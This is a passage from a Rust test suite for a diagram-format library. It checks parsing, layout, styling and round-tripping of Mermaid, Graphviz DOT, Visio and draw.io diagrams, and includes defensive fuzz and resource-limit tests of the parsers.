        if api.style.fill != Some(Fill::Solid(Color::rgb(0xDB, 0xEA, 0xFE))) {
            return Err(format!("forward classDef fill not applied on A: {:?}", api.style.fill));
        }
        let dec = page.shapes.iter().find(|s| s.name == "C").ok_or("missing node C")?;
        if dec.style.fill != Some(Fill::Solid(Color::rgb(0xFE, 0xF3, 0xC7))) {
            return Err(format!("style fill not applied on C: {:?}", dec.style.fill));
        }
        // Verify all 8 nodes have finite, distinct laid-out centers.
        let mut centers = Vec::new();
        for name in ["A", "B", "C", "D", "E", "F", "G", "H"] {
            let sh = page.shapes.iter().find(|s| s.name == name).ok_or("missing node")?;
            if !sh.xform.is_finite() {
                return Err(format!("non-finite xform on {name}"));
            }
            centers.push((sh.xform.pin_x, sh.xform.pin_y));
        }
        for i in 0..centers.len() {
            for j in (i + 1)..centers.len() {
                let d = (centers[i].0 - centers[j].0).hypot(centers[i].1 - centers[j].1);
                if d < 0.25 {
                    return Err(format!("nodes {i} and {j} overlapped (dist={d:.3})"));
                }
            }
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        let items = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced empty display list".into());
        }
        let svg_out = write_page_svg(&rt, 0, &StubFonts, &DrawOptions::default());
        if !svg_out.contains("<svg") {
            return Err("SVG export missing <svg>".into());
        }
        Ok(())
    });

    // 52. Mermaid sequenceDiagram: participants, actors, lifelines, horizontal message arrows, self-msg, notes
    r.run("mermaid-sequence-diagram-lifelines-messages", || {
        let src = br#"
        sequenceDiagram
            title Auth Handshake
            participant U as Browser
            actor Ops
            participant API
            U->>+API: POST /oauth/token
            API-->>-U: 200 JWT
            API->API: Refresh cache
            Ops-->API: Inspect metrics
            Note over U,API: TLS 1.3 mutually authenticated
        "#;
        let (doc, loaded) = mermaid::read(src).map_err(|e| e.to_string())?;
        if doc.title != "Auth Handshake" || loaded.nodes != 3 || loaded.edges != 4 {
            return Err(format!(
                "unexpected sequence stats: title={:?} nodes={} edges={}",
                doc.title, loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let lifelines = page.shapes.iter().filter(|s| s.name.starts_with("Lifeline.")).count();
        if lifelines != 3 {
            return Err(format!("expected 3 lifelines, got {lifelines}"));
        }
        let connectors = page.shapes.iter().filter(|s| s.is_1d).count();
        if connectors != 7 {
            return Err(format!("expected 3 lifelines + 4 messages = 7 1D shapes, got {connectors}"));
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        if draw_page(&rt, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("sequence draw_page empty".into());
        }
        Ok(())
    });

    // 53. Mermaid classDiagram & erDiagram blocks + relations
    r.run("mermaid-class-and-er-diagrams", || {
        let cls = br#"
        classDiagram
            class Diagram {
                +pages Vec~Page~
                +alloc_id() u32
            }
            class Page {
                +shapes Vec~Shape~
            }
            Diagram *-- Page : contains
            Page o-- Shape : references
            Shape <|-- Connector : extends
            Connector : +is_1d bool
        "#;
        let (cdoc, cloaded) = mermaid::read(cls).map_err(|e| e.to_string())?;
        if cloaded.nodes != 4 || cloaded.edges != 3 {
            return Err(format!("classDiagram stats mismatch: nodes={} edges={}", cloaded.nodes, cloaded.edges));
        }
        let nat_c = write_diagram(&cdoc, None).map_err(|e| e.to_string())?;
        let rt_c = read_diagram(&nat_c).map_err(|e| e.to_string())?;
        if draw_page(&rt_c, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("classDiagram draw_page empty".into());
        }

        let er = br#"
        erDiagram
            USER ||--o{ ORDER : places
            ORDER ||--|{ LINE_ITEM : contains
            USER {
                uuid id PK
                string email
            }
        "#;
        let (edoc, eloaded) = mermaid::read(er).map_err(|e| e.to_string())?;
        if eloaded.nodes != 3 || eloaded.edges != 2 {
            return Err(format!("erDiagram stats mismatch: nodes={} edges={}", eloaded.nodes, eloaded.edges));
        }
        let nat_e = write_diagram(&edoc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&nat_e).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 54. Adversarial Mermaid: 40-deep subgraphs, 300k-token bomb, >8 MiB input, invalid UTF-8, control bomb
    r.run("mermaid-adversarial-deep-subgraphs-token-bomb-utf8-control", || {
        // 40-deep nested subgraphs
        let mut deep = String::from("flowchart TD\n");
        for i in 0..40 {
            deep.push_str(&format!("subgraph sg_{i} [Level {i}]\n"));
        }
        deep.push_str("A --> B\n");
        for _ in 0..40 {
            deep.push_str("end\n");
        }
        if !matches!(mermaid::read(deep.as_bytes()), Err(mermaid::MermaidError::Limit(_))) {
            return Err("40-deep nested Mermaid subgraphs were not refused".into());
        }

        // 300k-token bomb
        let mut bomb = String::from("flowchart TD\n");
        for _ in 0..100_000 {
            bomb.push_str("A --> B\n");
        }
        if !matches!(mermaid::read(bomb.as_bytes()), Err(mermaid::MermaidError::Limit(_))) {
            return Err("300k-token Mermaid bomb was not refused".into());
        }

        // >8 MiB input
        let huge = vec![b' '; mermaid::MAX_INPUT_BYTES + 16];
        if !matches!(mermaid::read(&huge), Err(mermaid::MermaidError::Limit(_))) {
            return Err(">8 MiB Mermaid input was not refused".into());
        }

        // Invalid UTF-8 & control bombs
        if mermaid::read(b"\xff\xfe\xfdflowchart TD\nA-->B").is_ok() {
            return Err("invalid UTF-8 accepted by Mermaid reader".into());
        }
        if mermaid::read(b"flowchart TD\nA\x00B --> C").is_ok() {
            return Err("NUL control bomb accepted by Mermaid reader".into());
        }
        if mermaid::read(b"flowchart TD\nA\x07B --> C").is_ok() {
            return Err("BEL control char accepted by Mermaid reader".into());
        }
        Ok(())
    });

    // 55. Adversarial Mermaid: unclosed strings/brackets, 500 KiB huge label, cyclic graphs & self-loops, truncation fuzz
    r.run("mermaid-adversarial-unclosed-huge-labels-cycles-fuzz", || {
        // Unclosed quote & bracket + unclosed pipe label: zero panics
        let _ = mermaid::read(b"flowchart TD\nA[\"unclosed label --> B\nC -->|unclosed pipe\n");
        let _ = mermaid::read(b"flowchart TD\nA([unclosed stadium\nB{{unclosed hex");

        // 500 KiB huge label -> truncated cleanly with Report note and writable to .odiagram!
        let huge_lbl = format!("flowchart TD\nA[\"{}\"] --> B\n", "X".repeat(500 * 1024));
        let (doc_big, loaded_big) = mermaid::read(huge_lbl.as_bytes()).map_err(|e| format!("huge label err: {e}"))?;
        if !loaded_big.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped report for 500 KiB Mermaid label".into());
        }
        let nat_big = write_diagram(&doc_big, None).map_err(|e| format!("write huge label .odiagram: {e}"))?;
        let _ = read_diagram(&nat_big).map_err(|e| format!("read huge label .odiagram: {e}"))?;

        // Cyclic graph + self-loop
        let cyc = b"flowchart TD\nA --> B --> C --> A\nA --> A\nB <--> C\n";
        let (doc_cyc, loaded_cyc) = mermaid::read(cyc).map_err(|e| e.to_string())?;
        if loaded_cyc.nodes != 3 || loaded_cyc.edges != 5 {
            return Err(format!("cyclic Mermaid mismatch: nodes={} edges={}", loaded_cyc.nodes, loaded_cyc.edges));
        }
        let nat_cyc = write_diagram(&doc_cyc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&nat_cyc).map_err(|e| e.to_string())?;

        // Byte-truncation sweep over a rich Mermaid document
        let sample = "flowchart LR\nsubgraph g1 [G1]\nA[Start] -->|go| B{Check}\nend\nB --> C((Done))\n";
        for cut in 0..=sample.len() {
            let _ = mermaid::read(&sample.as_bytes()[..cut]);
        }
        Ok(())
    });

    // 56. Graphviz DOT digraph: clusters -> Containers, rankdir, defaults, all shapes, HTML labels, chained edges, layout
    r.run("dot-digraph-clusters-chained-edges-html-styles-layout", || {
        let src = br##"
        // Architecture graph
        /* Block comment with -> fake edges */
        # Hash comment
        digraph CloudArch {
            rankdir=LR;
            node [shape=box, style="filled,rounded", fillcolor=lightblue, color="#1E3A8A"];
            edge [color="#334155"];

            subgraph cluster_edge {
                label="Edge Tier";
                style=dashed;
                gw [label=<<b>API</b><br/>Gateway &amp; TLS>, shape=box, fillcolor="#DBEAFE"];
                auth [label="{<f0> Auth | <f1> OIDC | <f2> RBAC}", shape=record];
            }
            subgraph cluster_data {
                label="Data Tier";
                db [label="Primary DB", shape=cylinder, fillcolor=lightgreen];
                cache [label="Cache", shape=circle, fillcolor=lightyellow];
            }
            dec [label="Allowed?", shape=diamond, fillcolor=peachpuff];
            obs [label="Telemetry", shape=hexagon, style="filled,bold"];
            ext [label="Client", shape=ellipse];

            ext -> gw -> auth -> dec [label="request"];
            dec -> db [label="write", style=bold, dir=both];
            dec -> cache [label="read", style=dashed, dir=forward];
            dec -> obs [label="audit", dir=none];
            obs -> gw [label="alert", dir=back];
        }
        "##;
        let (doc, loaded) = dot::read(src).map_err(|e| e.to_string())?;
        if doc.title != "CloudArch" || loaded.nodes != 7 || loaded.edges != 7 {
            return Err(format!(
                "unexpected DOT stats: title={:?} nodes={} edges={}",
                doc.title, loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let clusters: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        if clusters.len() != 2 {
            return Err(format!("expected 2 cluster containers, got {}", clusters.len()));
        }
        let gw = page.shapes.iter().find(|s| s.name == "gw").ok_or("missing gw")?;
        if gw.text.plain_string() != "API\nGateway & TLS" {
            return Err(format!("HTML label stripping mismatch: {:?}", gw.text.plain_string()));
        }
        let auth = page.shapes.iter().find(|s| s.name == "auth").ok_or("missing auth")?;
        if auth.text.plain_string() != "Auth\nOIDC\nRBAC" {
            return Err(format!("record label mismatch: {:?}", auth.text.plain_string()));
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        if draw_page(&rt, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("DOT draw_page empty".into());
        }
        let svg_out = write_page_svg(&rt, 0, &StubFonts, &DrawOptions::default());
        if !svg_out.contains("<svg") {
            return Err("DOT SVG export missing <svg>".into());
        }
        Ok(())
    });

    // 57. Graphviz DOT undirected graph, node-set edge fanout, ports, string concatenation, BT/RL rankdir
    r.run("dot-undirected-graph-node-groups-ports-concat", || {
        let src = br#"
        strict graph Mesh {
            rankdir=BT;
            a [label="Node " + "Alpha", shape=circle];
            b [label="Node Beta", shape=ellipse];
            { a; b } -- { c; d } [style=dashed];
            c:n -- d:s [dir=both, label="sync"];
        }
        "#;
        let (doc, loaded) = dot::read(src).map_err(|e| e.to_string())?;
        if loaded.nodes != 4 || loaded.edges != 5 {
            return Err(format!("undirected DOT mismatch: nodes={} edges={}", loaded.nodes, loaded.edges));
        }
        let page = &doc.pages[0];
        let a = page.shapes.iter().find(|s| s.name == "a").ok_or("missing a")?;
        if a.text.plain_string() != "Node Alpha" {
            return Err(format!("string concat mismatch: {:?}", a.text.plain_string()));
        }
        // Undirected edges without `dir` have end_arrow == 0; explicit `dir=both` has begin=4, end=4.
        let both_arrows = page
            .shapes
            .iter()
            .filter(|s| s.is_1d)
            .filter(|s| s.style.stroke.as_ref().is_some_and(|st| st.begin_arrow == 4 && st.end_arrow == 4))
            .count();
        let no_arrows = page
            .shapes
            .iter()
            .filter(|s| s.is_1d)
            .filter(|s| s.style.stroke.as_ref().is_some_and(|st| st.begin_arrow == 0 && st.end_arrow == 0))
            .count();
        if both_arrows != 1 || no_arrows != 4 {
            return Err(format!("arrow counts wrong: both={both_arrows} none={no_arrows}"));
        }
        let nat = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&nat).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 58. Adversarial DOT: 40-deep subgraphs, 300k-token bomb, >8 MiB input, invalid UTF-8, control bomb
    r.run("dot-adversarial-deep-subgraphs-token-bomb-utf8-control", || {
        // 40-deep nested subgraphs
        let mut deep = String::from("digraph Deep {\n");
        for i in 0..40 {
            deep.push_str(&format!("subgraph cluster_{i} {{\n"));
        }
        deep.push_str("a -> b;\n");
        for _ in 0..40 {
            deep.push_str("}\n");
        }
        deep.push_str("}\n");
        if !matches!(dot::read(deep.as_bytes()), Err(dot::DotError::Limit(_))) {
            return Err("40-deep nested DOT subgraphs were not refused".into());
        }

        // 300k-token bomb
        let mut bomb = String::from("digraph Bomb {\n");
        for _ in 0..100_000 {
            bomb.push_str("a -> b;\n");
        }
        bomb.push_str("}\n");
        if !matches!(dot::read(bomb.as_bytes()), Err(dot::DotError::Limit(_))) {
            return Err("300k-token DOT bomb was not refused".into());
        }

        // >8 MiB input
        let huge = vec![b' '; dot::MAX_INPUT_BYTES + 16];
        if !matches!(dot::read(&huge), Err(dot::DotError::Limit(_))) {
            return Err(">8 MiB DOT input was not refused".into());
        }

        // Invalid UTF-8 & control bombs
        if dot::read(b"\xff\xfedigraph G { a -> b }").is_ok() {
            return Err("invalid UTF-8 accepted by DOT reader".into());
        }
        if dot::read(b"digraph G { a\x00 -> b }").is_ok() {
            return Err("NUL control bomb accepted by DOT reader".into());
        }
        Ok(())
    });

    // 59. Adversarial DOT: unclosed comments/strings/HTML, 80-deep HTML, 500 KiB huge label + \N expansion, cycles, fuzz
    r.run("dot-adversarial-unclosed-html-huge-labels-cycles-fuzz", || {
        if !matches!(dot::read(b"digraph G { /* unclosed comment"), Err(dot::DotError::Syntax(_))) {
            return Err("unclosed DOT block comment accepted".into());
        }
        if !matches!(dot::read(b"digraph G { a [label=\"unclosed] }"), Err(dot::DotError::Syntax(_))) {
            return Err("unclosed DOT string accepted".into());
        }
        if !matches!(dot::read(b"digraph G { a [label=<<b>unclosed] }"), Err(dot::DotError::Syntax(_))) {
            return Err("unclosed DOT HTML label accepted".into());
        }
        // 80-deep nested HTML tags refused
        let deep_html = format!(
            "digraph G {{ a [label=<{}text{}>]; }}",
            "<b>".repeat(80),
            "</b>".repeat(80)
        );
        if !matches!(dot::read(deep_html.as_bytes()), Err(dot::DotError::Limit(_))) {
            return Err("80-deep nested HTML label was not refused".into());
        }

        // 500 KiB huge label + \N amplification guard -> bounded cleanly and writable to .odiagram!
        let big_id = "N".repeat(800);
        let huge_lbl = format!(
            "digraph G {{ {big_id} [label=\"{}{}\"]; }}",
            "\\N".repeat(2000),
            "Y".repeat(500 * 1024)
        );
        let (doc_big, loaded_big) = dot::read(huge_lbl.as_bytes()).map_err(|e| format!("huge DOT label err: {e}"))?;
        if !loaded_big.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped report for 500 KiB DOT label".into());
        }
        let nat_big = write_diagram(&doc_big, None).map_err(|e| format!("write huge DOT .odiagram: {e}"))?;
        let _ = read_diagram(&nat_big).map_err(|e| format!("read huge DOT .odiagram: {e}"))?;

        // Cyclic graph + self-loop
        let cyc = b"digraph C { a -> b -> c -> a; a -> a; }";
        let (doc_cyc, loaded_cyc) = dot::read(cyc).map_err(|e| e.to_string())?;
        if loaded_cyc.nodes != 3 || loaded_cyc.edges != 4 {
            return Err(format!("cyclic DOT mismatch: nodes={} edges={}", loaded_cyc.nodes, loaded_cyc.edges));
        }
        let nat_cyc = write_diagram(&doc_cyc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&nat_cyc).map_err(|e| e.to_string())?;

        // Byte-truncation sweep over a valid DOT graph
        let sample = "digraph G { subgraph cluster_0 { a [label=<<b>A</b>>]; a -> b; } }\n";
        for cut in 0..=sample.len() {
            let _ = dot::read(&sample.as_bytes()[..cut]);
        }
        Ok(())
    });

    // 60. Visio 2013+ QuickStyle Theme Matrix fidelity: theme1.xml clrScheme + indices 0..=7 & 100..=106 + tint/shade + round-trip
    r.run("vsdx-quickstyle-theme-matrix-fidelity", || {
        let pkg = minimal_pkg(&[
            (
                "[Content_Types].xml",
                br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/></Types>"#,
            ),
            (
                "_rels/.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#,
            ),
            (
                "visio/document.xml",
                br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            ),
            (
                "visio/_rels/document.xml.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/theme" Target="theme/theme1.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#,
            ),
            (
                "visio/theme/theme1.xml",
                br#"<?xml version="1.0"?><a:theme xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" name="QuickMatrix"><a:themeElements><a:clrScheme name="QuickMatrix"><a:dk1><a:srgbClr val="102030"/></a:dk1><a:lt1><a:srgbClr val="F0F2F4"/></a:lt1><a:dk2><a:srgbClr val="203040"/></a:dk2><a:lt2><a:srgbClr val="D0D4D8"/></a:lt2><a:accent1><a:srgbClr val="2060C0"/></a:accent1><a:accent2><a:srgbClr val="C04020"/></a:accent2><a:accent3><a:srgbClr val="20A060"/></a:accent3><a:accent4><a:srgbClr val="C08000"/></a:accent4><a:accent5><a:srgbClr val="8040C0"/></a:accent5><a:accent6><a:srgbClr val="0080A0"/></a:accent6><a:hlink><a:srgbClr val="0000FF"/></a:hlink><a:folHlink><a:srgbClr val="800080"/></a:folHlink></a:clrScheme></a:themeElements></a:theme>"#,
            ),
            (
                "visio/pages/pages.xml",
                br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><PageSheet><Cell N="PageWidth" V="11"/><Cell N="PageHeight" V="8.5"/></PageSheet><Rel r:id="rId1"/></Page></Pages>"#,
            ),
            (
                "visio/pages/_rels/pages.xml.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#,
            ),
            (
                "visio/pages/page1.xml",
                br##"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
                    <Shape ID="1" Name="ThemedMatrix">
                        <Cell N="PinX" V="2"/><Cell N="PinY" V="4"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                        <Cell N="QuickStyleFillColor" V="2"/><Cell N="QuickStyleFillMatrix" V="3"/>
                        <Cell N="QuickStyleLineColor" V="1"/><Cell N="QuickStyleLineMatrix" V="3"/>
                        <Cell N="QuickStyleFontColor" V="101"/><Cell N="QuickStyleShadowColor" V="103"/>
                        <Cell N="FillPattern" V="1"/>
                        <Cell N="FillForegnd" V="0" F="THEMEGUARD(THEMEVAL(&quot;FillColor&quot;))"/>
                        <Cell N="LineColor" V="0" F="THEMEGUARD(THEMEVAL(&quot;LineColor&quot;))"/>
                        <Cell N="ShdwPattern" V="1"/>
                        <Cell N="ShdwForegnd" V="0" F="THEMEVAL(&quot;ShadowColor&quot;)"/>
                        <Text>QuickStyle</Text>
                    </Shape>
                    <Shape ID="2" Name="VariantInherited">
                        <Cell N="PinX" V="6"/><Cell N="PinY" V="4"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                        <Cell N="QuickStyleFillColor" V="106"/><Cell N="QuickStyleFillMatrix" V="5"/>
                        <Cell N="QuickStyleLineColor" V="0"/>
                        <Cell N="QuickStyleFontColor" V="7"/>
                        <Cell N="FillForegnd" V="0" F="Inh"/>
                        <Text>Variant</Text>
                    </Shape>
                </Shapes></PageContents>"##,
            ),
        ]);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| e.to_string())?;
        let s1 = doc.pages[0].shape(1).ok_or("missing shape 1")?;
        if s1.style.fill != Some(Fill::Solid(Color::rgb(230, 179, 166))) {
            return Err(format!("shape 1 QuickStyleFillMatrix tint wrong: {:?}", s1.style.fill));
        }
        if s1.style.stroke.as_ref().and_then(|s| s.color) != Some(Color::rgb(22, 67, 134)) {
            return Err(format!("shape 1 QuickStyleLineMatrix shade wrong: {:?}", s1.style.stroke));
        }
        if s1.text.char_styles.first().map(|c| c.color) != Some(Color::rgb(0x10, 0x20, 0x30)) {
            return Err(format!("shape 1 QuickStyleFontColor wrong: {:?}", s1.text.char_styles));
        }
        if s1.style.shadow.map(|sh| sh.color) != Some(Color::rgb(0x20, 0x30, 0x40)) {
            return Err(format!("shape 1 QuickStyleShadowColor wrong: {:?}", s1.style.shadow));
        }
        let s2 = doc.pages[0].shape(2).ok_or("missing shape 2")?;
        if s2.style.fill != Some(Fill::Solid(Color::rgb(24, 120, 72))) {
            return Err(format!("shape 2 variant 106 + matrix 5 wrong: {:?}", s2.style.fill));
        }
        // Round-trip .vsdx preserves raw QuickStyle cells and THEMEGUARD formulas verbatim!
        let rt_vsdx = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&rt_vsdx).map_err(|e| e.to_string())?;
        let rt_s1 = rt.pages[0].shape(1).ok_or("missing rt shape 1")?;
        if rt_s1.cells.get("QuickStyleFillMatrix").and_then(|c| c.val.as_f64()) != Some(3.0) {
            return Err("QuickStyleFillMatrix lost on .vsdx round-trip".into());
        }
        if rt_s1.cells.get("FillForegnd").and_then(|c| c.formula.as_deref())
            != Some("THEMEGUARD(THEMEVAL(\"FillColor\"))")
        {
            return Err("FillForegnd THEMEGUARD formula lost on .vsdx round-trip".into());
        }
        let nat = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt_nat = read_diagram(&nat).map_err(|e| e.to_string())?;
        if draw_page(&rt_nat, 0, &StubFonts, &DrawOptions::default()).is_empty() {
            return Err("QuickStyle draw_page empty".into());
        }
        Ok(())
    });

    // 61. launch::unprotect skips OOXML/ODF encryption probing for "mmd" and "dot"
    r.run("launch-unprotect-mmd-dot-passthrough", || {
        let mmd = b"flowchart TD\nA --> B\n".to_vec();
        if launch::unprotect("mmd", mmd.clone(), None)? != mmd {
            return Err("launch::unprotect mutated mmd bytes".into());
        }
        let dot = b"digraph G { a -> b; }\n".to_vec();
        if launch::unprotect("dot", dot.clone(), None)? != dot {
            return Err("launch::unprotect mutated dot bytes".into());
        }
        Ok(())
    });

    // 62. Security-verifier-4 regressions (#1-#5): UTF-8 DOT escapes, class OOM, DOT AttrMap OOM, O(N^2) Mermaid & entity scans, QuickStyle bounds
    r.run("security-verifier-4-regressions-1-to-5", || {
        // #1: Multi-byte UTF-8 immediately after backslash in DOT double-quoted string must never panic.
        let utf8_esc = "digraph G { a [label=\"\\é\\😀\"]; a -> b; }";
        let (doc_u, _) = dot::read(utf8_esc.as_bytes()).map_err(|e| format!("utf8 escape DOT err: {e}"))?;
        let a_sh = doc_u.pages[0].shapes.iter().find(|s| s.name == "a").ok_or("missing node a")?;
        if a_sh.text.plain_string() != "\\é\\😀" {
            return Err(format!("utf8 escape text mismatch: {:?}", a_sh.text.plain_string()));
        }

        // #2: Mermaid `class` statement with 4,096 targets and a 1 MiB class name must not amplify memory.
        let mut ids = String::new();
        for i in 0..4096 {
            if i > 0 {
                ids.push(',');
            }
            ids.push_str(&format!("n{i}"));
        }
        let huge_cname = "C".repeat(1024 * 1024);
        let mmd_amp = format!("flowchart TD\nA --> B\nclass {ids} {huge_cname}\n");
        let (doc_amp, _) = mermaid::read(mmd_amp.as_bytes()).map_err(|e| format!("class amp err: {e}"))?;
        if doc_amp.pages[0].shapes.len() != 3 {
            return Err("unexpected shape count in class amp test".into());
        }

        // #3: DOT consecutive `[...][...]` shares MAX_ATTRS_PER_LIST cap, and unknown default attrs are not cloned across edges.
        let mut too_many_lists = String::from("digraph G { a ");
        for i in 0..300 {
            too_many_lists.push_str(&format!("[k{i}=v{i}]"));
        }
        too_many_lists.push_str("; }");
        if !matches!(dot::read(too_many_lists.as_bytes()), Err(dot::DotError::Limit(_))) {
            return Err("300 consecutive DOT [...] attr lists exceeded cap but was not refused".into());
        }
        let val_4k = "Z".repeat(4000);
        let mut dot_amp = String::from("digraph G {\nedge [");
        for i in 0..40 {
            if i > 0 {
                dot_amp.push(',');
            }
            dot_amp.push_str(&format!("unknown_{i}=\"{val_4k}\""));
        }
        dot_amp.push_str("];\n");
        for i in 0..2000 {
            dot_amp.push_str(&format!("a -> b_{};\n", i % 64));
        }
        dot_amp.push_str("}\n");
        let (_, l_amp) = dot::read(dot_amp.as_bytes()).map_err(|e| format!("dot attr amp err: {e}"))?;
        if l_amp.edges != 2000 {
            return Err(format!("expected 2000 edges, got {}", l_amp.edges));
        }

        // #4a: `normalize_label_breaks` on 4,200 '<' + 1 MiB 'a' runs in O(N), not O(N^2).
        let mmd_lt = format!(
            "flowchart TD\nA[\"{}{}\"] --> B\n",
            "<".repeat(4200),
            "a".repeat(1024 * 1024)
        );
        let _ = mermaid::read(mmd_lt.as_bytes()).map_err(|e| format!("lt bomb err: {e}"))?;

        // #4b: Chained `A -- a --- B --> C` parses as 2 distinct edges (`---` with label "a", then `-->`), not swallowed.
        let mmd_chain = b"flowchart LR\nA -- a --- B --> C\n";
        let (doc_ch, l_ch) = mermaid::read(mmd_chain).map_err(|e| format!("chain err: {e}"))?;
        if l_ch.nodes != 3 || l_ch.edges != 2 {
            return Err(format!(
                "chained inline edge mismatch: nodes={} edges={}",
                l_ch.nodes, l_ch.edges
            ));
        }
        let conns: Vec<&Shape> = doc_ch.pages[0].shapes.iter().filter(|s| s.is_1d).collect();
        let has_undir_a = conns.iter().any(|c| {
            c.text.plain_string() == "a" && c.style.stroke.as_ref().is_some_and(|st| st.end_arrow == 0)
        });
        let has_arrow = conns
            .iter()
            .any(|c| c.text.plain_string().is_empty() && c.style.stroke.as_ref().is_some_and(|st| st.end_arrow == 4));
        if !has_undir_a || !has_arrow {
            return Err("A -- a --- B --> C did not produce separate undirected labeled edge + arrow edge".into());
        }

        // #5: DOT HTML entity `&` storm is O(N), and bogus out-of-range QuickStyleFillMatrix does not fabricate a fill.
        let amp_html = format!("digraph G {{ a [label=<{}>]; }}", "&".repeat(4000));
        let _ = dot::read(amp_html.as_bytes()).map_err(|e| format!("amp html err: {e}"))?;
        let bogus_qs_pkg = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="QuickStyleFillMatrix" V="999999"/></Shape></Shapes></PageContents>"#,
            None,
        );
        let (doc_qs, _) = vsdx::read(&bogus_qs_pkg).map_err(|e| format!("bogus qs err: {e}"))?;
        let qs_sh = doc_qs.pages[0].shape(1).ok_or("missing shape 1")?;
        if qs_sh.style.fill.is_some() {
            return Err(format!("unrecognized QuickStyleFillMatrix=999999 fabricated a fill: {:?}", qs_sh.style.fill));
        }
        Ok(())
    });

    // ── Wave 5 Track 2: draw.io / diagrams.net (.drawio) Round-Trip & Adversarial Suite ──

    // 64. Multi-page uncompressed .drawio round-trip (pages, layers, swimlane container, shapes, fills/gradients/strokes/rotations/flips, UserObject Shape Data + link, glued connectors + waypoints + arrowheads + edge labels)
    r.run("drawio-multipage-rich-roundtrip", || {
        let mut doc = Diagram::new();
        doc.pages.clear();

        // Page 1: Architecture with 2 layers, swimlane container + child, varied shapes & glued connectors.
        let mut p1 = Page::new(1, "System Architecture");
        p1.width_in = 12.0;
        p1.height_in = 9.0;
        p1.grid_spacing_in = 10.0 / drawio::PX_PER_IN;
        p1.cells.insert("User.DrawioBackground".into(), Cell::str("#f8fafc"));
        p1.layers.push(Layer { id: 0, name: "Services".into(), visible: true, lock: false, ..Default::default() });
        p1.layers.push(Layer { id: 1, name: "HiddenNotes".into(), visible: false, lock: true, ..Default::default() });

        // Swimlane container (id 10) holding child shape (id 11).
        let mut lane = Shape::new_rect(10, 1.0, 4.0, 4.0, 3.0);
        lane.layer_members = vec![0];
        lane.structure = Structure {
            kind: StructureKind::Container { margin_in: 0.15, lock_membership: false },
            members: vec![11],
            relationships: None,
        };
        lane.style.fill = Some(Fill::Solid(Color::rgb(0xE0, 0xF2, 0xFE)));
        lane.text = ShapeText::plain("Cluster Lane");
        p1.add_shape(lane);

        // Rounded rect child inside swimlane with linear gradient, rotation, flip, shadow, Shape Data & Hyperlink.
        let mut s_api = Shape::new_rect(11, 1.5, 4.75, 2.0, 1.0);
        s_api.layer_members = vec![0];
        s_api.xform.angle = -45.0_f64.to_radians(); // 45° CW in draw.io
        s_api.xform.flip_x = true;
        s_api.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![GeomRow::Preset { name: "roundRect".into(), adj: vec![("adj".into(), 20_000)] }],
            ..Default::default()
        }];
        s_api.style.fill = Some(Fill::Linear {
            stops: vec![
                GradientStop { pos: 0.0, color: Color::rgb(0x25, 0x63, 0xEB) },
                GradientStop { pos: 1.0, color: Color::rgb(0x60, 0xA5, 0xFA) },
            ],
            angle_deg: 270.0, // south
        });
        s_api.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x1E, 0x3A, 0x8A)),
            width_pt: 2.25, // 3 px
            dash: DashPattern::Dash,
            rounding_in: 0.2,
            ..Default::default()
